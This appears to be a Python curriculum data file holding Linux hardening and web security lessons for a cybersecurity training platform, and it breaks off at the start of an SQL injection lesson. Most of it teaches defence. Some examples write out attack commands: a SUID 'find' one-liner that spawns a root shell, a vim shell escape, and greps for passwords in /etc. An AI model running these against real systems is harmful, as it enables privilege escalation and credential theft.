"""
CyberLab Ethiopia — Complete Cybersecurity Curriculum Data (Part 2)
Courses:
3. Linux for Cybersecurity (Beginner)
4. Web Application Security (Intermediate)
"""

COURSE_3_DATA = {
    'slug': 'linux-for-cybersecurity',
    'title': 'Linux for Cybersecurity',
    'category_slug': 'linux-and-system-security',
    'difficulty': 'beginner',
    'duration_hours': 9.0,
    'short_desc': 'Practical Linux system administration, shell scripting, POSIX permissions, process monitoring, and defensive system hardening for security analysts.',
    'description': (
        'Linux for Cybersecurity develops hands-on competency in operating, auditing, and hardening Linux distributions. '
        'Students explore the Filesystem Hierarchy Standard (FHS), command-line text processing with grep/awk/sed, '
        'POSIX access permissions, SUID privilege escalation vectors, security log inspection, and SSH/firewall hardening.'
    ),
    'modules': [
        {
            'title': 'Module 1: Linux Architecture & Terminal Command Line Mastery',
            'description': 'The Linux filesystem hierarchy, stream text processing, and systemd process management.',
            'sort_order': 1,
            'lessons': [
                {
                    'title': 'The Linux Filesystem Hierarchy (FHS) & Shell Basics',
                    'short_desc': 'Navigate standard root directories (/etc, /var/log, /proc, /bin) and understand device abstractions.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Navigate the Linux Filesystem Hierarchy Standard (FHS).\n"
                        "Understand key security-relevant directories (/etc, /var/log, /proc, /dev).\n"
                        "Apply standard bash navigation and inspection commands (ls, cd, pwd, find)."
                    ),
                    'section_intro': (
                        "<p>Linux is the operating system powering global cloud infrastructure, cybersecurity appliances, and ethical hacking distributions (like Kali Linux). Mastering the Linux Filesystem Hierarchy Standard (FHS) allows an investigator to rapidly locate configuration files, user credentials, security logs, and running process memory.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Single Root Tree Hierarchy</h4>"
                        "<p>Unlike Windows which uses drive letters (<code>C:</code>, <code>D:</code>), Linux mounts all storage devices under a single inverted root tree starting at <code>/</code>.</p>"
                        "<h4>Critical Directories for Cybersecurity Analysts</h4>"
                        "<table class='table-cyber my-3'>"
                        "  <thead><tr><th>Directory</th><th>Purpose</th><th>Security Significance</th></tr></thead>"
                        "  <tbody>"
                        "    <tr><td><code>/etc</code></td><td>Host-specific system configuration files</td><td>Stores user accounts (<code>/etc/passwd</code>), password hashes (<code>/etc/shadow</code>), and service configs</td></tr>"
                        "    <tr><td><code>/var/log</code></td><td>Variable log data</td><td>System authentication logs, web server access logs, kernel messages</td></tr>"
                        "    <tr><td><code>/proc</code></td><td>Virtual pseudo-filesystem for kernel and process states</td><td>Live process memory, opened file descriptors, kernel tunables (<code>/proc/sys/net</code>)</td></tr>"
                        "    <tr><td><code>/tmp</code></td><td>Temporary files (world-writable)</td><td>Common staging area for attacker payloads, sticky bit permissions</td></tr>"
                        "    <tr><td><code>/dev</code></td><td>Device special files</td><td>Block and character devices, cryptographic random generators (<code>/dev/urandom</code>)</td></tr>"
                        "  </tbody>"
                        "</table>"
                    ),
                    'section_examples': (
                        "<h4>Searching for Critical Security Files with find</h4>"
                        "<pre><code class='language-bash'># Find all world-writable files across the filesystem (potential security risk)\n$ find / -type f -perm -0002 2>/dev/null | head -n 10\n\n# Locate files modified in the last 24 hours (incident triage)\n$ find /var/www/html/ -type f -mtime -1\n\n# Search for configuration files containing 'password' or 'secret'\n$ grep -rnI \"password\" /etc/ 2>/dev/null | head -n 5</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Exploring the /proc Pseudo-Filesystem</h4>"
                        "<pre><code class='language-bash'># Inspect environmental variables of process ID 1 (systemd)\n$ sudo strings /proc/1/environ | head -n 5\n\n# View active Linux kernel version and build architecture\n$ cat /proc/version\n# Linux version 6.5.0-generic (buildd@glibc) ... SMP PREEMPT_DYNAMIC</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Editing System Files as Root without Backups:</strong> Modifying <code>/etc/fstab</code> or <code>/etc/sudoers</code> without creating a timestamped <code>.bak</code> copy first.</li>"
                        "  <li><strong>Misunderstanding /tmp Permissions:</strong> Storing confidential application secrets in <code>/tmp</code> without realizing any user on the system can read them.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Mount <code>/tmp</code> with <code>noexec,nosuid,nodev</code> flags in <code>/etc/fstab</code> to prevent binaries from executing in temporary directories.</li>"
                        "  <li>Always use <code>visudo</code> to safely edit the sudoers file with syntax validation.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>The Linux FHS organizes the entire operating system into standardized paths. Understanding where credentials (/etc), logs (/var/log), and volatile state (/proc) live is fundamental for both offense and defense.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>Linux Foundation: Filesystem Hierarchy Standard 3.0</li>"
                        "  <li>Linux Journey: Command Line Navigation</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                },
                {
                    'title': 'Text Processing & Stream Editing (grep, awk, sed)',
                    'short_desc': 'Extract and analyze security logs, web traffic patterns, and IP addresses with regex pipelines.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Filter security logs using regular expressions with grep.\n"
                        "Transform structured tab/space-delimited data using awk.\n"
                        "Perform stream find-and-replace operations with sed."
                    ),
                    'section_intro': (
                        "<p>Linux security analysts routinely inspect gigabytes of authentication, proxy, and firewall logs. Knowing how to construct concise command-line pipelines using grep, awk, and sed turns hours of manual scrolling into seconds of precise data extraction.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Big Three CLI Text Processors</h4>"
                        "<ul>"
                        "  <li><strong>grep (Global Regular Expression Print):</strong> Filters and outputs lines matching a specific pattern. Flags: <code>-E</code> (extended regex), <code>-i</code> (case-insensitive), <code>-v</code> (invert match).</li>"
                        "  <li><strong>awk:</strong> A full programming language optimized for column-based structured data. Splits input lines into positional fields: <code>$1</code>, <code>$2</code>, ..., <code>$NF</code>.</li>"
                        "  <li><strong>sed (Stream Editor):</strong> Non-interactive text transformation stream engine. Primarily used for search-and-replace: <code>s/old/new/g</code>.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Real-World SOC Log Analysis Pipeline</h4>"
                        "<pre><code class='language-bash'># Task: Find top 5 attacking IP addresses attempting SSH brute-force\n$ grep \"Failed password\" /var/log/auth.log \\\n    | awk '{print $(NF-3)}' \\\n    | sort \\\n    | uniq -c \\\n    | sort -nr \\\n    | head -n 5\n\n# Output:\n# 1420 196.188.12.4\n#  890 203.0.113.88\n#  432 198.51.100.12\n#  110 10.0.4.15\n#   45 192.168.1.102</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Batch Sanitizing Configs with sed</h4>"
                        "<pre><code class='language-bash'># Safely disable root login in OpenSSH config\n$ sudo sed -i 's/^#*PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config\n\n# Verify change\n$ grep \"PermitRootLogin\" /etc/ssh/sshd_config\n# PermitRootLogin no</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using In-Place Edit (<code>sed -i</code>) without Backup:</strong> Modifying a production config without creating a backup copy.</li>"
                        "  <li><strong>Greedy Regular Expressions:</strong> Matching more characters than intended due to greedy wildcards like <code>.*</code>.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always test sed expressions in terminal stdout before adding the <code>-i</code> (in-place) flag.</li>"
                        "  <li>Use <code>awk '{print $1}'</code> for whitespace-delimited columns and <code>awk -F: '{print $1}'</code> for custom delimiters like colons.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Piping grep, awk, and sed together forms the quintessential Linux analysis toolkit for rapid log parsing, threat hunting, and automated incident triage.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>GNU Awk User's Guide (GAWK)</li>"
                        "  <li>Regular Expressions Reference: regular-expressions.info</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                },
                {
                    'title': 'Process Lifecycle, Daemons & systemd Management',
                    'short_desc': 'Audit background processes, track systemd service units, and identify hidden persistence daemons.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Inspect running processes with ps, top, and htop.\n"
                        "Manage systemd services, timers, and startup units (systemctl).\n"
                        "Detect unauthorized persistence mechanisms (cron jobs, systemd services)."
                    ),
                    'section_intro': (
                        "<p>When adversaries breach a Linux server, their immediate goal is establishing persistence—ensuring their malicious reverse shell or cryptocurrency miner restarts automatically upon reboot. Security analysts must know how to inspect process trees and audit systemd units.</p>"
                    ),
                    'section_explanation': (
                        "<h4>Process Hierarchy in Linux</h4>"
                        "<p>Every process in Linux is spawned by a parent process, forming a tree rooted at PID 1 (<code>systemd</code>). Every process has a unique Process ID (PID) and Parent Process ID (PPID).</p>"
                        "<h4>Common Persistence Locations</h4>"
                        "<ul>"
                        "  <li><strong>Cron Scheduling Tables:</strong> <code>/etc/crontab</code>, <code>/etc/cron.*</code>, <code>/var/spool/cron/crontabs/</code>.</li>"
                        "  <li><strong>systemd Services:</strong> <code>/etc/systemd/system/</code> and <code>/lib/systemd/system/</code>.</li>"
                        "  <li><strong>Shell Startup Files:</strong> <code>~/.bashrc</code>, <code>~/.profile</code>, <code>/etc/profile.d/</code>.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Scanning Crontabs for Suspicious Commands</h4>"
                        "<pre><code class='language-bash'># Check scheduled tasks across all local users\nfor user in $(cut -f1 -d: /etc/passwd); do\n    crontab -u \"$user\" -l 2>/dev/null | grep -v \"^#\" && echo \"Crontab found for $user\"\ndone</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Inspecting Service Status and Killing Rogue Processes</h4>"
                        "<pre><code class='language-bash'># Check status of Nginx web daemon\n$ systemctl status nginx\n\n# Identify CPU-hogging rogue processes\n$ ps aux --sort=-%cpu | head -n 5\n\n# Terminate a rogue process gracefully (SIGTERM) or forcefully (SIGKILL)\n$ sudo kill -15 2841\n$ sudo kill -9 2841</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Killing Processes without Investigating Parentage:</strong> Terminating a rogue child process without finding the parent daemon that instantly respawns it.</li>"
                        "  <li><strong>Ignoring Hidden systemd Timers:</strong> Checking only crontabs while missing modern <code>systemd.timer</code> units used for persistence.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Audit all enabled systemd units regularly: <code>systemctl list-unit-files --state=enabled</code>.</li>"
                        "  <li>Run file integrity monitoring tools (AIDE, Tripwire) over <code>/etc/systemd/</code>.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>System daemons and cron jobs are frequent persistence targets. Using systemctl and process tree inspection helps uncover rogue background activity.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>systemd.service Man Page: systemd.service(5)</li>"
                        "  <li>MITRE ATT&CK: Scheduled Task/Job (T1053)</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                }
            ]
        },
        {
            'title': 'Module 2: Permissions, User Privileges & Authentication',
            'description': 'POSIX file permissions, SUID binaries, sudo privilege escalation, and security audit logs.',
            'sort_order': 2,
            'lessons': [
                {
                    'title': 'POSIX File Permissions & SUID Privilege Escalation',
                    'short_desc': 'Master read/write/execute octal bits, umask, SUID/SGID vulnerabilities, and GTFOBins exploits.',
                    'duration_mins': 30,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Calculate octal and symbolic POSIX permissions (chmod 755, 644).\n"
                        "Understand Special Bits: SUID (4000), SGID (2000), and Sticky Bit (1000).\n"
                        "Identify misconfigured SUID binaries vulnerable to privilege escalation (GTFOBins)."
                    ),
                    'section_intro': (
                        "<p>In Linux, every file and directory has discrete ownership and permission flags. The SUID (Set User ID) bit allows a program to execute with the privileges of the file owner (often root). When misapplied to administrative utilities, SUID binaries become dangerous privilege escalation pathways.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Three Permission Sets</h4>"
                        "<p>Permissions apply to three entities: <strong>Owner (User)</strong>, <strong>Group</strong>, and <strong>Others (World)</strong>.</p>"
                        "<table class='table-cyber my-3'>"
                        "  <thead><tr><th>Permission</th><th>Symbol</th><th>Octal Value</th><th>Meaning on Files</th><th>Meaning on Directories</th></tr></thead>"
                        "  <tbody>"
                        "    <tr><td>Read</td><td>r</td><td>4</td><td>View file contents</td><td>List directory contents (ls)</td></tr>"
                        "    <tr><td>Write</td><td>w</td><td>2</td><td>Modify file contents</td><td>Create/delete files inside directory</td></tr>"
                        "    <tr><td>Execute</td><td>x</td><td>1</td><td>Run file as program</td><td>Enter directory (cd)</td></tr>"
                        "  </tbody>"
                        "</table>"
                        "<h4>The SUID Bit (4000)</h4>"
                        "<p>When SUID is set (e.g. <code>-rwsr-xr-x</code>), any unprivileged user who executes the file automatically runs with root privileges. Legitimate example: <code>/bin/passwd</code> needs root to write to <code>/etc/shadow</code>. Dangerous example: setting SUID on <code>/usr/bin/find</code> or <code>/usr/bin/vim</code>.</p>"
                    ),
                    'section_examples': (
                        "<h4>Finding SUID Binaries on Linux</h4>"
                        "<pre><code class='language-bash'># Find all SUID binaries owned by root across the system\n$ find / -perm -4000 -user root -type f 2>/dev/null\n\n# Vulnerability: If /usr/bin/find has SUID set, an attacker gets root instantly:\n$ find . -exec /bin/sh -p \\; -quit\n# whoami\n# root</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Setting and Auditing File Permissions</h4>"
                        "<pre><code class='language-bash'># Create a private sensitive script\n$ touch /opt/backup.sh\n$ chmod 700 /opt/backup.sh\n$ ls -l /opt/backup.sh\n# -rwx------ 1 root root 0 Nov 23 14:00 /opt/backup.sh\n\n# Audit SUID bits in /usr/bin\n$ ls -l /bin/passwd\n# -rwsr-xr-x 1 root root 68208 Nov 23 14:00 /bin/passwd</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Using chmod 777:</strong> Granting world-read/write/execute on directories to 'fix' permission errors during development.</li>"
                        "  <li><strong>Setting SUID on Interpreters:</strong> Setting SUID on bash, python, or perl scripts. Linux kernels ignore SUID on scripts for security reasons.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Run periodic audits against GTFOBins (gtfobins.github.io) to ensure no misconfigured SUID binaries exist.</li>"
                        "  <li>Set umask to <code>027</code> in <code>/etc/profile</code> so new files default to <code>640</code> (owner read/write, group read, others none).</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Strict POSIX permissions enforce least privilege on files. SUID binaries must be audited regularly to close privilege escalation vectors.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>GTFOBins: Unix Binaries Curated for Privilege Escalation</li>"
                        "  <li>Linux chmod(1) and chown(1) Man Pages</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                },
                {
                    'title': 'User Account Security, sudo Privileges & PAM',
                    'short_desc': 'Manage /etc/passwd and /etc/shadow, configure least-privilege sudoers rules, and understand PAM modules.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Inspect Linux account databases (/etc/passwd, /etc/shadow, /etc/group).\n"
                        "Configure granular, least-privilege sudoers policies without NOPASSWD risks.\n"
                        "Understand Pluggable Authentication Modules (PAM) structure."
                    ),
                    'section_intro': (
                        "<p>Direct root logins are disabled on modern production Linux servers. Instead, administrators log in as unprivileged users and escalate privileges selectively through <code>sudo</code>. Misconfigurations in <code>/etc/sudoers</code> are among the most common ways attackers escalate privileges.</p>"
                    ),
                    'section_explanation': (
                        "<h4>Account Database Anatomy</h4>"
                        "<p><code>/etc/passwd</code> (World-readable):</p>"
                        "<pre><code class='language-text'>username:x:1001:1001:Abebe Tadesse:/home/abebe:/bin/bash\n  1      2  3    4         5            6          7</code></pre>"
                        "<ol>"
                        "  <li>Username</li>"
                        "  <li>Password placeholder (<code>x</code> indicates hash is stored in <code>/etc/shadow</code>)</li>"
                        "  <li>User ID (UID, 0 is always root)</li>"
                        "  <li>Group ID (GID)</li>"
                        "  <li>GECOS / User description</li>"
                        "  <li>Home directory</li>"
                        "  <li>Default login shell</li>"
                        "</ol>"
                        "<p><code>/etc/shadow</code> (Root-only readable): Contains cryptographic password hashes, salt, and password expiration aging policies.</p>"
                    ),
                    'section_examples': (
                        "<h4>Secure Sudoers Rule vs. Insecure NOPASSWD Rule</h4>"
                        "<pre><code class='language-text'># ❌ DANGEROUS: Grants full root without password verification\njohn ALL=(ALL:ALL) NOPASSWD: ALL\n\n# ❌ DANGEROUS: Wildcard sudo binary that allows shell escape\njohn ALL=(ALL) /usr/bin/vim\n\n# ✅ SECURE: Granular privilege restricted strictly to restarting web service\njohn ALL=(ALL) /usr/bin/systemctl restart nginx</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Locking Dormant Accounts & Verifying Sudo Privileges</h4>"
                        "<pre><code class='language-bash'># Check what commands current user can run with sudo\n$ sudo -l\n# User abebe may run the following commands:\n#     (ALL) /usr/bin/systemctl restart nginx\n\n# Lock a former employee or compromised account\n$ sudo passwd -l former_user\n\n# Expire account immediately\n$ sudo usermod --expiredate 1 former_user</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Assigning UID 0 to Non-Root Users:</strong> Creating administrative accounts with UID 0 in <code>/etc/passwd</code>.</li>"
                        "  <li><strong>Using Wildcard Sudo Commands:</strong> Allowing users to run editors (vim, nano, less) as root, which feature built-in shell escape commands (<code>:!/bin/sh</code>).</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always edit sudoers with <code>sudo visudo</code> to catch syntax errors before saving.</li>"
                        "  <li>Enforce password aging and lock accounts after consecutive failed attempts via <code>pam_tally2</code> or <code>pam_faillock</code>.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Linux account security relies on separating identity (/etc/passwd) from password hashes (/etc/shadow) and enforcing fine-grained sudo rules.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>Sudoers Manual: sudoers(5)</li>"
                        "  <li>Red Hat Enterprise Linux: Managing User Accounts and Groups</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                }
            ]
        },
        {
            'title': 'Module 3: System Hardening & Defensive Configuration',
            'description': 'Securing OpenSSH, host firewall configuration with UFW and iptables, and service isolation.',
            'sort_order': 3,
            'lessons': [
                {
                    'title': 'Securing OpenSSH: Key-Based Auth & Hardening',
                    'short_desc': 'Disable password logins, implement Ed25519 SSH keys, configure port limits, and deploy Fail2ban.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Generate and deploy modern Ed25519 cryptographic SSH keypairs.\n"
                        "Harden OpenSSH daemon configuration (/etc/ssh/sshd_config).\n"
                        "Deploy Fail2ban to block automated SSH brute-force bots."
                    ),
                    'section_intro': (
                        "<p>OpenSSH is the universal remote administration gateway for Linux servers. Because port 22 is constantly targeted by automated worldwide botnets, securing SSH with key-based authentication and rate-limiting is mandatory for any internet-facing system.</p>"
                    ),
                    'section_explanation': (
                        "<h4>Production SSH Hardening Configuration</h4>"
                        "<p>Key settings in <code>/etc/ssh/sshd_config</code>:</p>"
                        "<ul>"
                        "  <li><code>PermitRootLogin no</code>: Prevents direct root login; users must authenticate with individual accounts first.</li>"
                        "  <li><code>PasswordAuthentication no</code>: Disables password authentication; only cryptographic SSH keys are accepted.</li>"
                        "  <li><code>PubkeyAuthentication yes</code>: Enforces public key verification.</li>"
                        "  <li><code>MaxAuthTries 3</code>: Limits failed attempts before dropping the TCP socket.</li>"
                        "  <li><code>X11Forwarding no</code>: Disables GUI display forwarding vulnerabilities.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Generating Ed25519 SSH Keys</h4>"
                        "<pre><code class='language-bash'># Generate modern Ed25519 key with a secure passphrase\n$ ssh-keygen -t ed25519 -C \"student@cyberlab.local\"\n\n# Copy public key to target remote server\n$ ssh-copy-id -i ~/.ssh/id_ed25519.pub user@server.cyberlab.local\n\n# Test connection\n$ ssh -i ~/.ssh/id_ed25519 user@server.cyberlab.local</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Verifying Fail2ban Defense against Brute-Force</h4>"
                        "<pre><code class='language-bash'># Install and start Fail2ban\n$ sudo apt install fail2ban -y\n$ sudo systemctl enable --now fail2ban\n\n# Check active banned IP addresses\n$ sudo fail2ban-client status sshd\n# Status for the jail: sshd\n# |- Filter\n# |  |- Currently failed: 2\n# |  `- Total failed:     84\n# `- Actions\n#    |- Currently banned: 3\n#    `- Banned IP list:   198.51.100.4 203.0.113.12 196.188.1.9</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Disabling Passwords before Verifying Key Access:</strong> Locking yourself out of the remote server by setting <code>PasswordAuthentication no</code> without testing key-based login in a separate terminal.</li>"
                        "  <li><strong>Generating Unencrypted Private Keys:</strong> Pressing enter through the passphrase prompt when generating SSH keys.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Use modern Ed25519 keys rather than legacy 1024-bit RSA keys.</li>"
                        "  <li>Always keep an active SSH session open while restarting <code>sshd</code> to verify your changes before disconnecting.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Disabling password logins in favor of Ed25519 keys and deploying Fail2ban eliminates 99% of automated SSH scanning attacks.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OpenSSH Security Best Practices Guide</li>"
                        "  <li>Fail2ban Configuration Documentation</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                },
                {
                    'title': 'Host Firewalls: UFW & IPTables Rules',
                    'short_desc': 'Configure default-deny firewall policies, allow specific ports, and inspect kernel packet filters.',
                    'duration_mins': 25,
                    'difficulty': 'beginner',
                    'type': 'text',
                    'learning_objectives': (
                        "Configure host-level firewall policies using UFW (Uncomplicated Firewall).\n"
                        "Construct granular iptables filtering rules across INPUT, OUTPUT, and FORWARD chains.\n"
                        "Enforce Default-Deny ingress security posture."
                    ),
                    'section_intro': (
                        "<p>A host-based firewall is the last line of network defense. Even if an attacker reaches the machine through the perimeter, the host firewall prevents unauthorized inbound connections and blocks outbound malicious command-and-control beacons.</p>"
                    ),
                    'section_explanation': (
                        "<h4>Default-Deny Philosophy</h4>"
                        "<p>A secure firewall policy drops all incoming traffic by default and explicitly whitelists only the ports and subnets required for operational business needs:</p>"
                        "<ul>"
                        "  <li><strong>Default Ingress:</strong> DROP / REJECT.</li>"
                        "  <li><strong>Default Egress:</strong> ALLOW (or restricted to required DNS/HTTP outbound).</li>"
                        "  <li><strong>Whitelisted Services:</strong> Explicitly permit port 22 (SSH) and ports 80/443 (Web).</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Configuring UFW Step-by-Step</h4>"
                        "<pre><code class='language-bash'># Set default policies\n$ sudo ufw default deny incoming\n$ sudo ufw default allow outgoing\n\n# Allow SSH and Web ports\n$ sudo ufw allow 22/tcp comment 'Remote SSH Admin'\n$ sudo ufw allow 80/tcp comment 'HTTP'\n$ sudo ufw allow 443/tcp comment 'HTTPS'\n\n# Enable firewall\n$ sudo ufw enable\n$ sudo ufw status verbose</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Inspecting Underlying IPTables Rules</h4>"
                        "<pre><code class='language-bash'># Display active kernel packet filtering rules with packet counters\n$ sudo iptables -L INPUT -v -n\n# Chain INPUT (policy DROP 12 packets, 720 bytes)\n#  pkts bytes target prot opt in  out source         destination\n#   420 31200 ACCEPT all  --  lo  *   0.0.0.0/0      0.0.0.0/0\n#  1240  102K ACCEPT tcp  --  *   *   0.0.0.0/0      0.0.0.0/0    tcp dpt:22</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Enabling Firewall without Allowing SSH:</strong> Locking yourself out of a remote cloud server by running <code>ufw enable</code> before running <code>ufw allow 22</code>.</li>"
                        "  <li><strong>Forgetting Loopback Interface:</strong> Blocking <code>lo</code> (127.0.0.1) traffic, which breaks local inter-process communication between web servers and databases.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Always ensure loopback traffic (<code>-i lo</code>) is permitted without restriction.</li>"
                        "  <li>Allow established connections so return traffic for outbound requests is recognized: <code>ufw allow out ...</code>.</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Enforcing a strict default-deny firewall policy using UFW or iptables ensures only authorized services can receive incoming network packets.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>Ubuntu UFW Documentation</li>"
                        "  <li>Netfilter / IPTables Project Documentation</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'linux-security-lab',
                }
            ]
        }
    ]
}


COURSE_4_DATA = {
    'slug': 'web-application-security',
    'title': 'Web Application Security',
    'category_slug': 'web-application-security',
    'difficulty': 'intermediate',
    'duration_hours': 12.0,
    'short_desc': 'Comprehensive offensive analysis and secure coding defenses for modern web applications based on the OWASP Top 10 vulnerabilities.',
    'description': (
        'Web Application Security trains software engineers and security analysts in identifying, exploiting, and remediating web flaws. '
        'Students master the mechanics of SQL Injection, Cross-Site Scripting (XSS), Cross-Site Request Forgery (CSRF), '
        'Insecure Direct Object References (IDOR), and modern HTTP security headers through interactive browser simulations.'
    ),
    'modules': [
        {
            'title': 'Module 1: Web Architecture & Database Injections',
            'description': 'HTTP request/response lifecycles, SQL Injection mechanics, and server-side template injection.',
            'sort_order': 1,
            'lessons': [
                {
                    'title': 'Client-Server Architecture, HTTP Headers & Cookies',
                    'short_desc': 'Inspect HTTP parameter tampering, session token management, and cookie security flags.',
                    'duration_mins': 25,
                    'difficulty': 'intermediate',
                    'type': 'text',
                    'learning_objectives': (
                        "Understand stateless client-server HTTP lifecycles.\n"
                        "Analyze session management via HTTP cookies.\n"
                        "Configure critical cookie security flags: HttpOnly, Secure, SameSite."
                    ),
                    'section_intro': (
                        "<p>Web applications operate over stateless HTTP. To maintain user login sessions and shopping carts, servers issue session tokens stored in client cookies. If these tokens are compromised, an attacker completely takes over the victim's authenticated session.</p>"
                    ),
                    'section_explanation': (
                        "<h4>The Three Essential Cookie Security Flags</h4>"
                        "<ul>"
                        "  <li><strong>HttpOnly:</strong> Blocks client-side JavaScript (via <code>document.cookie</code>) from accessing the cookie, neutralizing session hijacking via Cross-Site Scripting (XSS).</li>"
                        "  <li><strong>Secure:</strong> Guarantees the browser will only transmit the cookie over encrypted HTTPS connections, preventing plaintext sniffing on Wi-Fi networks.</li>"
                        "  <li><strong>SameSite (Strict / Lax):</strong> Prevents the browser from sending the cookie with cross-site requests, mitigating Cross-Site Request Forgery (CSRF) attacks.</li>"
                        "</ul>"
                    ),
                    'section_examples': (
                        "<h4>Hardening Cookies in Django settings.py</h4>"
                        "<pre><code class='language-python'># Security Hardening for Cookies in Django\nSESSION_COOKIE_HTTPONLY = True\nSESSION_COOKIE_SECURE = True       # Enforce HTTPS\nSESSION_COOKIE_SAMESITE = 'Lax'    # Protect against CSRF\n\nCSRF_COOKIE_HTTPONLY = True\nCSRF_COOKIE_SECURE = True\nCSRF_COOKIE_SAMESITE = 'Lax'</code></pre>"
                    ),
                    'section_demonstration': (
                        "<h4>Inspecting Set-Cookie Headers with Curl</h4>"
                        "<pre><code class='language-bash'>$ curl -I https://cyberlab.et/login/\n# HTTP/2 200\n# set-cookie: sessionid=w1e2r3t4...; HttpOnly; Secure; SameSite=Lax; Path=/\n# strict-transport-security: max-age=31536000; includeSubDomains</code></pre>"
                    ),
                    'section_common_mistakes': (
                        "<ul>"
                        "  <li><strong>Storing Sensitive Tokens in localStorage:</strong> Storing JWT access tokens in browser <code>localStorage</code> where any injected XSS script can read them instantly.</li>"
                        "  <li><strong>Missing SameSite Attribute:</strong> Defaulting to older browser behaviors that attach session cookies to third-party form submissions.</li>"
                        "</ul>"
                    ),
                    'section_best_practices': (
                        "<ul>"
                        "  <li>Store session and authentication tokens strictly in <code>HttpOnly; Secure; SameSite=Lax</code> cookies.</li>"
                        "  <li>Implement idle session timeouts and regenerate session IDs upon privilege elevation (login).</li>"
                        "</ul>"
                    ),
                    'section_summary': (
                        "<p>Proper session management requires configuring HttpOnly, Secure, and SameSite cookie attributes to protect user sessions from theft and forgery.</p>"
                    ),
                    'section_further_reading': (
                        "<ul>"
                        "  <li>OWASP Session Management Cheat Sheet</li>"
                        "  <li>RFC 6265bis: Cookies: HTTP State Management Mechanism</li>"
                        "</ul>"
                    ),
                    'attached_lab_slug': 'http-headers-lab',
                },
                {
                    'title': 'SQL Injection (SQLi): Dynamic Queries vs. Parameterized Defense',
                    'short_desc': 'Analyze in-band, boolean-blind, and union-based SQL injection, and implement parameterized ORM queries.',
                    'duration_mins': 35,
                    'difficulty': 'intermediate',
                    'type': 'interactive',
                    'learning_objectives': (
                        "Explain how dynamic string concatenation creates SQL injection vulnerabilities.\n"
                        "Execute Union-based and Boolean-blind SQL injection payloads in authorized test labs.\n"
                        "Remediate raw query concatenation using parameterized queries and Django ORM."
                    ),
                    'section_intro': (
                        "<p>SQL Injection (SQLi) has occupied the OWASP Top 10 for over two decades. It occurs when untrusted user input is directly concatenated into SQL command strings, causing the database interpreter to execute unauthorized commands that leak, modify, or delete database tables.</p>"
                    ),
                    'section_explanation': (
                        "<h4>Anatomy of a SQL Injection</h4>"
                        "<p>Consider a vulnerable login query:</p>"
